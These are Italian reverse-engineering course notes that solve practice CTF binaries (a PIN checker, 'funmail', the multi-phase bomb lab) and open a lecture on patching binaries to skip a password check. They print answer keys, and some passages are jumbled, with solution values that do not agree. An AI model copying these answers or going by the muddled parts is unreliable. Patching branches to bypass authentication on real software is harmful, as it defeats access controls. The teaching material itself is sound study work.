Ex 3: A bomb is going to explode! Defuse the first 4 levels, or go further if you can!

Vivamente consigliato il link riassuntivo di varie istruzioni: https://www.cs.virginia.edu/~evans/cs216/guides/x86.html\#:~:text=The%20mov%20instruction%20copies %20the,i.e.%20a%20register%20or%20memory (Attenzione: rendere eseguibili i singoli file:

- fare tasto destro e mettere la spunta su “Eseguibile”
- entrare nella cartella che contiene il file e lanciare il comando *chmod u+x nomefile*
- eseguire il file con *./nomefile*)

Inoltre, per capire di che tipo sono i file, basta dare il comando *file nomefile* e si capisce se sono binari da 32/64 bit

1) Hello World: Descrizione e soluzione

In questo esercizio, viene dato un file senza estensione “hello\_world”.

Quindi, assicurandosi di averlo reso eseguibile, si procederà ad aprirlo con IDA come indicato sopra. Soluzione

Prima di tutto, dovresti ricordare questa regola: *"* ***Non*** *hai il codice sorgente e ti daremo le informazioni su quale file puoi usare"*

Questo perché in uno scenario reale spesso non si dispone di alcun codice su cui è possibile sfruttare/controllare. Se ti forniamo il codice sorgente è solo perché potresti aver bisogno di una ricompilazione del codice in base al tuo sistema operativo e all'architettura.

Ma ora possiamo andare avanti e iniziare l'esercizio. Poiché abbiamo solo il file eseguibile, possiamo eseguirlo e fare alcuni test.

![Image on page 116, not described yet](images/27212a175304.webp)

Sembra che:

1. La password è alfanumerica;

2. La lunghezza della password è 4;

3. Dobbiamo indovinare la password / pin corretto.

Sulla base delle nostre lezioni sulla crittografia, potremmo fare un attacco di forza bruta, poiché la dimensione del vocabolario è di circa 40 cifre e dobbiamo provare solo 40 ^ 4; tuttavia, questo non è l'obiettivo di invertire, quindi dobbiamo trovare un altro modo. Dalla lezione precedente, conosciamo un comando utile, che è *objdump* visualizzare le informazioni dai file oggett*o*. Quindi, possiamo digitare sul nostro terminale quanto segue:

*objdump -d hello\_world*

Ora, possiamo concentrarci solo sulla funzione *main* :

![Image on page 117, not described yet](images/11ddcc2ae09a.webp)

Essendo codice assembly, occorre guardare solo le parti utili e le funzioni chiamate.

Facciamo alcune considerazioni:

1. Quando ci spostiamo con le istruzioni *callq* o *jump*, nella quarta colonna possiamo vedere alcune informazioni tra "\<" e "\>". Si può notare che tutti si riferiscono alle funzioni *main* o standard (ad esempio, *gets* e *puts*); questo significa che l'intero flusso di esecuzione in cui dobbiamo concentrarci è sul *main*;

2. Tra *74d* e *79b* abbiamo in sequenza una chiamata alla funzione *put* (output), *gets* (input) e *printf* (output); possiamo collegare queste tre istruzioni all'interazione utente-macchina:

*1. Puts* : "Inserisci il pin giusto \[...\]";

*2. Gets* : inseriamo un valore alfanumerico di 4 cifre;

*3. Printf* : "hai inserito \[...\]";

3. Dopo *79b*, ci sono 4 blocchi di istruzioni simili *movzbl - cmp - jne*; potremmo non avere familiarità con assembly, ma qui listiamo i link utili rispettivamente per le 3 funzioni.

*1. Movzbl* : Sposta Zero-Extended Byte su Long, cioè stiamo recuperando alcune cose. In particolare, esegui una MOV sul secondo argomento e porta entrambi gli argomenti alla stessa lunghezza con una cosa chiamata *zero-extend* (quindi, aggiungo degli zeri per fare in modo che, a livello di istruzioni esadecimali, si abbia la stessa lunghezza).

*2. Cmp* : confronta due campi dati numerici;

*3. Jne* : salto non uguale/jump not equal, e si basa sull'output di un'istruzione di confronto

```
(cmp);
```

*4.* Dove stanno saltando questi *jne*? Sempre sulla stessa istruzione: *7d1*. Significa che quando si verifica una mancata corrispondenza, saltiamo a questo punto. Subito dopo questa istruzione, c'è un *puts*: probabilmente il messaggio d’errore? Dovremmo anche notare qualcos'altro, che è quello che c'è subito dopo l'ultimo blocco di *movzbl-cmp-jne* e prima dell'istruzione in *7d1*: c'è un *printf,* 117 nello specifico, si chiama p*rint\_flag* all’istruzione 73

*5.* Sulla base dell'osservazione precedente, potremmo pensare che poiché il PIN ha 4 cifre e che il codice contiene 4 blocchi di confronto, ciò che il codice sta facendo è, per ogni cifra che abbiamo inserito, cercare corrispondenze. Ok, possiamo concentrarci sulle istruzioni *cmp*: c'è sempre un valore esadecimale che viene confrontato con *%al* (un registro chiamato *accumulatore*, quindi salva il risultato di operazioni I/O, chiamate interrupt, ecc.). Questi valori sono: 0x46, 0x6c, 0x34 e 0x67.

Possiamo semplicemente convertire questi valori esadecimali (quelli di fianco all’istruzione *cmp (numero),* *%al)* a decimale (quindi, quelli senza 0x) e poi in carattere (quindi, la posizione oppure *ord* in Python) per avere la password. Segue la codifica e soluzione:

1. 0x46 -\> 70 -\> F

2. 0x6c -\> 108 -\> l

3. 0x34 -\> 52 -\> 4

4. 0x67 -\> 103 -\> g

![Image on page 118, not described yet](images/96ca8a619745.webp)

Altra soluzione

Si può semplicemente chiamare *strings hello\_world* e si vede subito la flag. Soluzione spesso non ammessa.

2) Funmail: Testo e soluzione

Testo "One of our employees has locked himself out of his account. Can you help 'John Galt' recover his password? And no snooping around his emails you hear.”

Soluzione

Attenzione: Il file ELF è in 32 bit e, magari, la propria architettura è a 64 bit. L’errore, nello specifico, è *No such file or directory*. Nel dettaglio:

- In Arch Linux, basta installare le librerie a 32-bit con *sudo pacman -S lib32-glibc*, impostare il file come eseguibile (questo descritto sopra) e poi scrivere *./funmail*
- In Ubuntu, seguire il link: https://askubuntu.com/questions/454253/how-to-run-32-bit-app-inubuntu-64-bit

La descrizione dice:

*"Uno dei nostri dipendenti si è bloccato fuori dal suo account. puoi aiutare 'john galt' a recuperare la sua* *password? E non curiosare tra le sue e-mail che senti".*

John Galt ha perso la sua password e dobbiamo recuperarla. Possiamo iniziare eseguendo il programma:

![Image on page 119, not described yet](images/2aca9d44c137.webp)

È solo un problema di trovare una password corretta, o almeno sembra. Finora abbiamo visto tre strumenti che possono aiutarci a invertire le attività:

1. Objdump

2. Strings

3. IDA

In questo caso possiamo usare *strings* e guardare se la password è salvata all'interno dell'oggetto.

![Image on page 119, not described yet](images/a2dd0ea17fe4.webp)

“this-password-is-a-secret-to-everyone!” è una stringa che sembra interessante a livello risolutivo; proviamo ad immetterla.

![Image on page 119, not described yet](images/55940a7fd87d.webp)

E la bandiera viene catturata.

Quindi:

- Username: john galt
- Password: this-password-is-a-secret-to-everyone!
- Premere 1
- Si trova la flag

Soluzione alternativa

Inserendo un qualsiasi username, non si riesce ad entrare.

Si può notare che si fa riferimento ad un utente *john galt*; oltre a ciò, possiamo installare *ltrace*, sato per tracciare ed intercettare chiamate dinamiche da parte delle librerie del sistema.

Per esempio, eseguendo *ltrace ./funmail*, possiamo notare, inserendo come username *john galt*, la composizione logica del programma.

![Image on page 120, not described yet](images/cc3567a3b04e.webp)

Inserendo, per esempio, una stringa qualsiasi (nell’esempio visto, la stringa “*caso*”), si nota che si confronta una stringa chiamata *this-password-is-a-secret-to-everyone!*):

![Image on page 120, not described yet](images/ca414afcce82.webp)

Quindi, inserendola come password e user il buon *john galt*, si ottiene la flag in modo equivalente.

3) Bomb: Testo e soluzione

Testo

*You need to detonate the bomb.*

*It has several security levels.*

*This challenge is composed by 7 levels;* *however, we ask you to solve only the first four levels.*

Soluzione

Si noti che, oltre alla soluzione ufficiale e considerazioni/aggiunte/riscritture mie, si possono prendere come riferimento i link: https://www.cnblogs.com/sinkinben/p/12397430.html https://github.com/Ethan-Yan27/CSAPP-Labs/tree/master/yzf-Bomb%20lab (sole soluzioni)

Possiamo iniziare eseguendo il codice.

![Image on page 121, not described yet](images/f76d1162d2bb.webp)

Possiamo capire quanto segue:

1. Devono essere superate 6 fasi;

2. Se fai qualcosa di sbagliato la bomba esploderà.

Speriamo che IDA possa aiutarci. In primo luogo, vediamo che ci sono 6 funzioni, una per ogni fase; quindi, la mia idea in questo momento è di studiare una fase alla volta (suppongo che non siano correlate). Apriamo l’eseguibile in IDA e si può notare che dal main vengono chiamate una serie di funzioni.

La cosa logica da fare, dato che la bomba è composta da 6 fasi, è esaminare le singole funzioni.

*Fase 1* – Si clicca tra la lista delle funzioni su *phase\_1*

![Image on page 121, not described yet](images/87220c5e007e.webp)

Se inserissimo una stringa sbagliata, la bomba esplode (stampa di BOOM nella console).

La stringa presente nello screen dice:

*"Border relations with Canada have never been better".*

Possiamo provare a metterlo come valore.

![Image on page 122, not described yet](images/ff168af58219.webp)

La bomba non è esplosa (buon segno).

*Fase 2* - Si clicca tra la lista delle funzioni su *phase\_2*

Prima di tutto, nel *main* abbiamo che il programma utilizza *read\_line* per ottenere l'input dell'utente e metterlo su *rdi*. Quindi, chiama phase\_2.

![Image on page 122, not described yet](images/c50ab0b9f6b4.webp)

Innanzitutto, sta sottraendo 28 dal puntatore dello stack, il che probabilmente significa che sta preparando lo spazio per memorizzare alcune variabili. Si sposta *rsp* in *rsi* e chiama *read\_six\_numbers*. Facciamo doppio clic su questa funzione.

![Image on page 122, not described yet](images/826f42b95d48.webp)

Qui è di nuovo sottraendo 0x18 da *rsp*, quindi probabilmente verranno utilizzate altre variabili.

Ora segue una serie di *mov* e *lea*, e infine una chiamata alla funzione *sscanf*, funzione che legge l’input formattato da una stringa. Essa ha il seguente formato:

```
int sscanf(const char *str, const char *format, ...)
```

Parametri:

1. *str* − Questa è la stringa C che la funzione elabora come origine per recuperare i dati.

2. *format* − Questa è la stringa C che contiene uno o più dei seguenti elementi: Caratteri spazi vuoti, Caratteri non spazi vuoti e Identificatori formato

In questo caso, si può pensare il *format* come segnaposto, es. %s per le stringhe, %d per i decimali, etc. Per ogni specificatore di formato nella stringa di formato che recupera i dati, è necessario specificare un argomento aggiuntivo. Se si desidera memorizzare il risultato di un'operazione *sscanf* su una variabile regolare, è necessario precedere il suo identificatore con l'operatore di riferimento, cioè un segno di e

```
commerciale (&), come: int n; sscanf (str,"%d",&n);
```

Possiamo vedere che i registri utilizzati prima delle chiamate sono:

1. *Rdi*: che contiene la stringa inserita dall'utente

2. *Esi*: contiene una stringa caricata da un indirizzo specifico. Ispezionandolo, è, si ricava una variabile *unk\_4025C3* e, facendone doppio clic, ha come contenuto *%d %d %d %d %d %d*

3. *Rdx, rcx, r8, r9* che sono pieni di indirizzi a partire da *rsi* e aggiungendo *+0x4* ogni volta.

4. Notiamo che *rsi+10* e *rsi+14* vengono spostati nello stack

In pratica, quello che succede è che si hanno esattamente 6 numeri decimali immessi, dato che *sscanf* restituisce il numero di input letti correttamente in base al formato passato *(%d %d %d %d %d %d*), ovvero sei interi. Se sono 5 o meno, la bomba esploderà.

Tornando alla *fase2*, abbiamo capito che il programma si aspetta 6 numeri interi, ognuno ogni 4 byte a partire da *rsp*. L'input quindi dovrebbe essere qualcosa del genere:

*x1 x2 x3 x4 x5 x6*

Nel primo confronto leggiamo il primo numero *(rsp + 18h + var\_18 (che è -18h) == rsp+0h)* e lo confrontiamo con 1, se True la bomba non esplode.

*1 x2 x3 x4 x5 x6*

Ritornando nel punto in cui la funzione è caricata, esaminiamo attentamente cosa sta succedendo:

![Image on page 123, not described yet](images/38a69dbdbee5.webp)

Carichiamo il secondo numero *(rsp+4d)* nel registro *rbx* e in *rbp* sta caricando *rsp+18h (rsp+24d)* . Non sappiamo ancora cosa sia questo, ma andiamo avanti. Quindi, il blocco *loc\_400F17* fondamentalmente fa il seguente confronto: (*array\[i - 1\]\*2) == array\[i\]* dove:

1. *mov eax, \[rbx - 4\]*: *eax* contiene *array\[i - 1\]* poiché *rbx* contiene *array\[i\]* (e la struttura dell’istruzione è *dest – src*, pertanto sappiamo che il contenuto dell’array è sottratto quando si trova in *eax* 2. *add eax, eax* è equivalente ad *array\[i - 1\]\*2*, dato che aggiungiamo lo stesso dato

3. *cmp \[rbx\], eax* è equivalente a (*array\[i - 1\]\*2) == array\[i\]*, dato che confrontiamo il dato che ha subito una sottrazione e a cui sono stati aggiunti due volte lo stesso dato

E lo fa ciclando attraverso i sei numeri (aumentando *rsi* di 4) fino a quando *rbx* è diverso da *rbp*. Poiché *rbx* incrementa di 4 ogni variabile, per leggere 6 numeri avremo *rbx+20d*, dato che parte da *rbx+0*, e quindi a 123 *rbx+24d* ci sarebbe il 7° numero, che non esiste a causa del controllo precedente. Quindi, quando vengono confrontati 6 numeri corretti, la funzione termina.

Quindi, a partire da 1, l'input dovrebbe essere il seguente:

*1 2 4 8 16 32*

![Image on page 124, not described yet](images/d93d816a80bc.webp)

*Fase 3 -* Si clicca tra la lista delle funzioni su *phase\_3*

In questa funzione, salta subito all’occhio un’istruzione *switch*, completa di una serie di casi di scelta. In particolare, scorrendo in orizzontale, si va da *case 0* fino a *case 7* per poi avere *case 1*.

![Image on page 124, not described yet](images/947a544327e6.webp)

Ad esempio, un caso dello switch è il seguente:

![Image on page 124, not described yet](images/e7958dfc0109.webp)

Ok, prima dobbiamo capire il formato di input:

![Image on page 124, not described yet](images/a23c581f60a8.webp)

Dal commento "%d %d" immagino che stiamo parlando di due interi. Nell'offset con "18h + var\_10" memorizziamo il primo numero, in "18h+var\_C" il secondo.

I due valori memorizzati in "*18h + var\_10*" e "*18h + var\_C*" vengono utilizzati come segue:

1. "*18h + var\_10*": viene utilizzato per scegliere lo switch case

2. "*18h+var\_C*": viene confrontato con un valore costante salvato nel caso specifico dello switch (ad esempio, *0CFh, 185h, 0CEh*); si può quindi immaginare C stia per “costante”

Pertanto, se scegliamo il caso "0" dello switch, possiamo vedere che il valore costante utilizzato per il confronto è *0CFh*, che equivale a 207. Proviamo con il seguente input:

*0 207*

![Image on page 125, not described yet](images/c40abb3a30b0.webp)

Alternativamente, basta scegliere uno qualsiasi degli switch case; la condizione è scritta in modo tale che, dando un qualsiasi numero da 0 a 7 e uno dei numeri del confronto dei registri tradotti da esadecimale a decimale, si passa senza problemi.

Esempio caso 2, con 2C3 che in decimale equivale a 707. Si inserirà *2 707* e si passa alla fase 4.

*Fase 4 -* Si clicca tra la lista delle funzioni su *phase\_4*

![Image on page 125, not described yet](images/a15f7738577b.webp)

Come abbiamo fatto in precedenza, possiamo notare che dobbiamo indovinare due numeri, come si vede da %d %d. Possiamo vedere che:

1. *\[18h + var\_10\]* deve essere \<= *0Eh* (cioè 15), dato che si ha l’istruzione *cmp*;

2. *\[18h + var\_C\]* deve essere *0*, dato che abbiamo capito che *var\_C* deve essere valore costante e dopo si ha una *mov* che richiede almeno uno 0 come valore.

In *loc\_40103A*, viene chiamato *func4*, con *var\_10* come

![Image on page 126, not described yet](images/d5ad931338b3.webp)

parametro. Il suo valore di ritorno è testato con 0 (nel test di istruzioni *eax, eax*). Quindi, vorremmo avere un valore di ritorno per *func4* pari a zero.

Dobbiamo capire cosa fa la funzione *func4* presente nella lista delle funzioni a sinistra.

Al di là delle singole operazioni di sottrazione (sub), shift logico a destra (shr), shift aritmetico a destra (sar), quello che si dovrebbe notare è che:

1. È ricorsiva (dopo le operazioni, tende a richiamare *func4* partendo dall’indirizzo 400FCE)

![Image on page 126, not described yet](images/d89190096e2a.webp)

Si nota infatti che l’indirizzo finale delle chiamate viene anche dopo l’istruzione finale di *func4*.

2. Se andiamo sul caso base (che restituisce 0) evitiamo tutte le altre chiamate e quindi, dobbiamo solo capire come viene definito il caso base.

Dati i due numeri interi di prima e un numero che deve essere 0, si sa che la funzione ricorre e si ha quando si ha un numero costante; questo può essere quello del registro *esi*, quindi *0*. La struttura della chiamata di Le condizioni per il passaggio di phase\_4 sono l'input xx yy per far sì che func(0xe, 0x0, x) restituisca 0 e che x *func4(edx=0xe, esi=0x0, edi=x)*, e questa chiamata di funzione passa i parametri per registro. sia inferiore a 15 e y sia 0.

Essendoci tre registri principali, possiamo quindi inserire una cosa del tipo *7 0* e risolvere la fase.

Disassemblando la funzione, è evidente che gli argomenti sono tra 0 e 14, con il primo che deve essere almeno \>14 e il caso base prevede che l’altro elemento sia 0.

![Image on page 126, not described yet](images/4fdd7bafab18.webp)

![Image on page 127, not described yet](images/2a8879dbcb39.webp)

Il codice di func4 può essere tradotto in questo modo in C:

```
int func4(int a, int b, int x)
{
    x;                                 // edi
    int t1 = a - b;                    // eax
    int t2 = ((unsigned int)t1) >> 31; // ecx
    t1 = (t1 + t2) >> 1;
    t2 = t1 + b;
    if (t2 <= x)
    {
        t1 = 0;
        if (t2 < x)
            return 2 * func4(a, t2 + 1, x) + 1;
        return t1;
    }
    else
        return 2 * func4(t2 - 1, b, x);
}
```

Dobbiamo prestare attenzione a questa istruzione*: 400fd8: shr \$0x1f,%ecx*. Il termine shr implica un'operazione su un tipo unsigned (si legga il codice C sopra).

Pertanto, possiamo trovare x tramite loop:

```
int main()
{
    int x = 0;
    for (x = 0; x <= 15; x++)
    {
        int t = func4(0xe, 0x0, x);
        if (t == 0)
            printf("%d ", x);
    }
}
```

Con risultato: *(x,y) = (0,0), (1,0), (3,0), (7,0)*

Loro consigliano di fermarsi alla 4; io provo anche le altre.

*Fase 5 -* Si clicca tra la lista delle funzioni su *phase\_5*

![Image on page 128, not described yet](images/c681e0226b98.webp)

Questo pezzo controlla semplicemente che la lunghezza della stringa sia 6.

Si può notare un’altra cosa interessante sotto, nel campo *array\_3449* (sx) e, facendo doppio clic (dx):

![Image on page 128, not described yet](images/f09e6a874a56.webp)

![Image on page 128, not described yet](images/dc4b41f19559.webp)

Fondamentalmente, il programma sta creando una hash table nel seguente modo:

![Image on page 128, not described yet](images/d49f99733d25.webp)

La corrispondenza è quindi:

```
f(x) = hash_str[x & 0xf]
```

flyers corrisponde ai caratteri 9, F, E, 5, 6, 7 nella tabella hash, perciò, str\[i\] & 0xf (i=0,...,5) dovrebbe essere 9, F, E, 5, 6, 7. Possiamo controllare la tabella ASCII per ottenere i caratteri (componendo come struttura 0x3\[carattere\], tipo 0x3(9), etc.):

Conversione con https://www.rapidtables.com/convert/number/hex-to-ascii.html non mettendo 0x davanti: 0x39 9 0x3F ? 0x3E \> 0x35 5 0x36 6 0x37 7

A livello di codice C, potrebbe equivalere a:

```
void phase5(const char *input)
{
    const char *hash_str = "maduiersnfotvbyl";
    char array[7];
    int i = 0;
    for (i = 0; i < 6; i++)
        array[i] = hash_str[input[i] & 0xf];
    if (strings_not_equal(array, "flyers"))
        explode();
}
```

Pertanto, un input come riportato sopra, quindi: 9?\>567 basterà per farci passare questa fase.

*Fase 6 -* Si clicca tra la lista delle funzioni su *phase\_6*

![Image on page 129, not described yet](images/1287ddf967d1.webp)

Analizziamo attentamente cosa fa tutto il codice; fondamentalmente, esegue una push di tre dati in sequenza decrescente, (14-13-12), dopodiché viene chiamata la funzione *read\_six\_numbers*, stessa esaminata prima. Sapremo quindi che la funzione chiama esattamente 6 numeri e, presumibilmente i primi 3, sono in sequenza decrescente.

Continuando con l’analisi, si nota che sottraiamo *1* da *r13* e compariamo a 5; se \<= 5 allora avanziamo e consideriamo che si aggiunge 1, comparando a 6. Se questo non succede, la bomba esplode.

Quello che capiamo è che:

- ogni numero deve essere \<=6 e i primi numeri devono essere \<= 4

Successivamente, vengono fatti vari calcoli/spostamenti di registri di cui non è utile fornire i dettagli, essendo lunghetta; i primi 3 numeri devono essere \<= 5.

![Image on page 130, not described yet](images/d98d4d69d7db.webp)

Si consideri una spiegazione estesa presente ai due link sotto, ai quali mi aggancio per spiegare il resto del funzionamento del codice: https://yieldnullcom.translate.goog/blog/ed9209f92effdad6f9fe997fdfc120ecc89ea212/?\_x\_tr\_sl=auto&\_x\_tr\_tl=it&\_x\_tr\_hl=it&\_x\_tr\_pto=wapp https://yuhan2001-github-io.translate.goog/2021/04/01/bomblab/?\_x\_tr\_sl=auto&\_x\_tr\_tl=it&\_x\_tr\_hl=it&\_x\_tr\_pto=wapp Il primo pezzo può essere tradotto in C++ come:

```
for(int i=0;i<=5;i++)
{
         if(a[i]-1>5||a[i]-1<0)
       explode_bomb();
    else
        for(int j=i+1;j<=5;j++)
            if(a[j]==a[i])
               explode_bomb();
}
```

Il successivo blocco di codice controlla che i numeri messi usino 7 per operare con i registri; ci sono una serie di spostamenti successivi, come evidenziato dal seguente pezzo di codice:

![Image on page 130, not described yet](images/395cb94af13c.webp)

Ci son vari spostamenti che fondamentalmente sistemano il formato dei registri tra 4 e 8 byte; la cosa utile da sapere è *mov 7* del blocco sovrastante.

![Image on page 130, not described yet](images/7446c3d1cd65.webp)

Tradotto in *dump* esadecimale (quanto contiene attualmente la memoria):

![Image on page 131, not described yet](images/42915e47e0b3.webp)

A livello di codice, si traduce come segue

```
for(int i=0;a[i]!=a[6];i++)
{
    a[i]=7-a[i];
}
```

![Image on page 131, not described yet](images/1598e0a4c170.webp)

In dump corrisponde al seguente codice:

![Image on page 131, not described yet](images/8f4132ab0b73.webp)

L’ultima parte richiede, usando una serie di 6 numeri che, sottratti successivamente di 1 (*sub ebp, 1*)

![Image on page 132, not described yet](images/4178bb8d7f33.webp)

![Image on page 132, not described yet](images/be8ee105ec06.webp)

L’ordinamento segue questa logica (https://yieldnullcom.translate.goog/blog/ed9209f92effdad6f9fe997fdfc120ecc89ea212/?\_x\_tr\_sl=auto&\_x\_tr\_tl=it&\_x\_tr\_ hl=it&\_x\_tr\_pto=wapp) */\* ordiniamo la lista originale:* *\** *\* Value Index Calculation* *\* 0x39c 2 7 - a - 1 = 2 =\> a = 4* *\* 0x2b3 3 7 - b - 1 = 3 =\> b = 3* *\* 0x1dd 4 7 - c - 1 = 4 =\> c = 2* *\* 0x1bb 5 7 - d - 1 = 5 =\> d = 1* *\* 0x14c 0 7 - e - 1 = 0 =\> e = 6* *\* 0x0a8 1 7 - f - 1 = 1 =\> f = 5* *\* \*/*

*Phase\_6* richiede quindi l’inserimento di numeri in modo decrescente, seguendo l’ordine (7 −xxii−1) Usando il comando *p/x* (print hexadecimal) in *gdb*, notiamo che le variabili che gli indirizzi delle variabili corrispondono al seguente mapping:

- p/x \*(0x804c13c)@3
- \$1 = {0xf3, 0x6, 0x0)

Così via fino al 6, ottenendo come struttura: 1\|2\|3\|4\|5\|6

Valore originale: \|0xf3\|0x252\|0x2fb\|0x376\|0xdf\|0xea\|

Destinazione: \|4\|3\|2\|1\|6\|5\|

*Secret\_phase* Fase segreta (Ultima fase, dopo aver sconfitto tutti i livelli)

Si può notare dalla funzione *phase\_defused* che quando il numero di stringhe immesse è maggiore di 6, si arriva alla fase segreta, inserendo però un input fisso (stringa), nel livello 4, che ricordiamo leggeva 2 numeri (bastevoli per passare la fase) e una stringa fissa, in questo caso come si vede *DrEvil*.

![Image on page 133, not described yet](images/bbe03593837d.webp)

Inserendo ad esempio *0 0 DrEvil* su quella fase, si passa senza problemi alla fase segreta.

Quello che viene fatto in questa funzione è leggere l’input, eseguire spostamenti di registri, convertire una stringa a *long integer* con la funzione *strtol* e chiamare *fun7*.

![Image on page 133, not described yet](images/b28736ec3ab9.webp)

La funzione *fun7* formatta inizialmente i registri e confronta con *test* (che serve a fare l’and bit a bit dei registri) il contenuto di *rdi*; se sono uguali, mette tutto a 0.

Altrimenti, si nota che la funzione procede comparando due registri e:

- si ha una moltiplicazione per 2 (data da *add eax eax*)
- viene aggiunto 1 ad *eax*
- viene chiamata *fun7* ricorsivamente, fino a quando la chiamata di *fun7* è 0x8, che corrisponde ad 8.

Concludiamo che il flusso della funzione debba avere valore: 2 \* (1 + 2 \* fun(7)) che sarà 2 \* (1 + 2 \* 0) per effetto del ramo *else* che azzera.

Avremo quindi che inserendo *22* tutto funziona.

Ciò è evidente dal seguente disassembly; il primo e secondo elemento devono essere entrambi 2.

![Image on page 134, not described yet](images/c8b51888d197.webp)

Input di tutte le fasi:

1) Border relations with Canada have never been better.

2) 1 2 4 8 16 32

3) 7 327

4) 0 0 DrEvil

5) 9?\>567

6) 4 3 2 1 6 5

7) 22

*Welcome to my fiendish little bomb. You have 6 phases with which to blow yourself up. Have a nice day!* *Phase 1 defused. How about the next one?*

*Border relations with Canada have never been better.*

*That's number 2. Keep going!* *7 327*

*Halfway there!* *0 0 DrEvil*

*So you got that one. Try this one.* *9?\>567*

*Good work! On to the next...* *4 3 2 1 6 5*

*Curses, you've found the secret phase!*

*But finding it and solving it are quite different...* *22*

*Wow! You've defused the secret stage!*

*Congratulations! You've defused the bomb!*

## Lezione 12: Patching (Pier Paolo Tricomi)

Patch (in inglese "pezza", "toppa"), in informatica, indica una porzione di software progettata per aggiornare o migliorare un programma. Ciò include la risoluzione di vulnerabilità di sicurezza e altri bug generici: tali patch vengono anche chiamate fix o bugfix.

Il termine è solitamente associato:

- a dei piccoli aggiornamenti
- per applicare una fix ad un file binario con dei bug
- per cambiare il comportamento di un file binario (dato che non si possiede il codice sorgente, è l’unica opzione disponibile)

Si cerca quindi di cambiare il programma tramite analisi statica dello stesso. Cerchiamo di capire cosa fa il file binario e cerchiamo di cambiare i suoi byte per i nostri scopi (prima che vada effettivamente in esecuzione, modificando i byte)

Un’idea semplice di come dovrebbe funzionare il patching: prendiamo il codice presente, cerchiamo di apportare delle piccole modifiche e otteniamo in output un file simile ma diverso a quello che si sarebbe ottenuto in origine; in particolare, effettuiamo una modifica esattamente nel punto in cui ci interessa.

![Image on page 135, not described yet](images/9053c924f1ab.webp)

Quali strumenti utilizziamo?

In pratica, tutti gli analizzatori statici visti finora:

- IDA Pro la versione free non funziona bene
- Binja a pagamento
- Ghidra gratis, ma non funziona (per le patch, ma per decompilare è il numero uno, listen to me fellow reader)
- Editor esadecimale/Hex Editor Gratis e funziona abbastanza bene (per cose semplici)
- Radare2 Gratis e funziona abbastanza bene (per cose semplici)

La strategia con un editor esadecimale è così composta:

1. Eseguire una copia del file binario

2. Usare un disassembler per trovare le istruzioni da modificare.

3. Guardate i byte esadecimali e trovateli nel file binario.

4. Modificare i byte e salvare

5. Eseguite il binario patchato e si prega

Viene suggerito di dare un’occhiata agli operandi x86 al link: http://ref.x86asm.net/coder64.html Per trovare byte esadecimali nel file binario:

*Modo semplice*: Copiare i byte consecutivi dalla vista esadecimale del disassemblatore intorno alle all'istruzione da patchare e cercarli nel binario usando l'editor esadecimale. Individuare quindi i byte esatti 135 da patchare.

Assicurarsi che l'Editor esadecimale e il Disassembler condividano la stessa vista (tipo di

Endian, numero di byte raggruppati nella vista...).

Little Endian Il byte meno significativo è posizionato nel byte con l’indirizzo più basso

Big Endian Il byte più significativo è posizionato nel byte con l’indirizzo più basso

Little Endian Singolarmente Raggruppato

Little Endian Doppiamente Raggruppato 0x11 0x22 0x33 0x44 0x2211 0x4433

*Modo complicato*: Calcolarne il Relative Virtual Address (di più al link: https://stackoverflow.com/questions/2170843/va-virtual-address-rva-relative-virtual-address)

Ritradotto per dare un confronto ed una comprensione:

- *RVA (indirizzo virtuale relativo)*

In un file immagine, l'indirizzo di un elemento dopo che è stato caricato in memoria, a cui viene sottratto l'indirizzo di base del file immagine. L'RVA di un elemento è quasi sempre diverso dalla sua posizione all'interno del file su disco (puntatore al file).

In un file oggetto, un RVA è meno significativo perché le posizioni di memoria non sono assegnate. In questo caso, un RVA sarebbe un indirizzo all'interno di una sezione (descritta più avanti in questa tabella), a cui viene successivamente applicata una rilocazione durante il linking. Per semplicità, il compilatore dovrebbe impostare a zero il primo RVA di ogni sezione.

Questo è utile ad esempio nei driver:

- Si prende il driver relativo al processo attualmente in una sezione di memoria
- Si carica il file partendo dall’indirizzo virtuale del processo ora presente o del file
- Si calcola tramite un offset e si aggiunga la sezione base dell’indirizzo virtuale
- *VA (indirizzo virtuale/virtual address)*

Come RVA, ma l'indirizzo di base del file immagine non viene sottratto. L'indirizzo è chiamato "VA" perché Windows crea uno spazio VA distinto per ogni processo, indipendente dalla memoria fisica. Per quasi tutti gli scopi, un VA dovrebbe essere considerato solo un indirizzo. Un VA non è prevedibile come un RVA, perché il caricatore potrebbe non caricare l'immagine nella sua posizione preferita.

Questo riguarda:

- Fisicamente i processi, quindi capisce dove sono collocati. Sono usati dagli RVA per caricare file o librerie/driver alla bisogna.

NOTA BENE: confrontare sempre un gruppo di byte (editor esadecimale vs. disassembler) per verificare se si è trovata l'area giusta.

La strategia di Radare2, invece:

1. Eseguire una copia del binario

2. Aprire il binario in modalità di scrittura *r2 -w \<binary\>*

3. Avviare l'analisi *aaaaa*

4. Cercare la funzione desiderata *s \<function name\>* 5. Stampa la funzione decompilata *pdf*

6. Capire che cosa patchare *"use brain"*

7. Andare all'indirizzo da patchare *s \<address\>.*

8. Eseguire il patch utilizzando l'istruzione wa

9. Doppio controllo con pdf

![Image on page 137, not described yet](images/88fa1fa2d253.webp)

Alcune cose che si possono fare:

- riempire con NOP
- invertire i rami (JE \<-\> JNE)
- rimuovere i rami (NOP/JMP)
- modificare alcune costanti (ad esempio, stringhe/numeri)
- incollare nuove funzioni (non è così comune, ma può accadere)

Tempo di un’altra demo, di cui si dettagliano i passi di esecuzioni (cartella Demo che contiene *hello\_world3*). Quindi:

- Si va nella cartella Demo di questa lezione
- Si inserisce il file come eseguibile (in questo caso, *hello\_world3* con *chmod +x hello\_world3*) - Lo eseguiamo: *./helloworld*
- È un programmino molto semplice; infatti, basta inserire *password* ed ecco che riusciamo subito ad avere la flag. Noi vogliamo *modificarlo per fare in modo di ottenere sempre la flag anche inserendo* *la password sbagliata*.
- Apriamo il file *hello\_world3* in IDA
- Il file legge il file “psw.txt” per sapere la password da inserire, poi apre lo stream del file con *\_fgets*, poi chiude il file (*\_fclose*), usa la funzione *\_gets* per prendere l’input dall’utente, stampa con *printf* quanto trovato e compara le stringhe tra la password presente nel file e quella che inseriamo.
- Se la password è sbagliata, stampa “Wrong password”, altrimenti usa la funzione *print\_flag*

Soluzione

IDA ci mostra il flusso di esecuzione; questo non è male, ma IDA può fare molto di più, per esempio modificare il programma.

Spieghiamoci meglio: sappiamo che *hello\_world3* sta eseguendo un controllo della password e che se inseriamo la password corretta, otterremo i privilegi. Possiamo immaginare che il programma segua il seguente pseudocodice: *inserted\_psw \<- input()*

```
If check(real_psw, inserted_psw){
```

*give\_privileges() //true branch*

```
}
else{
exit(); //false branch
}
```

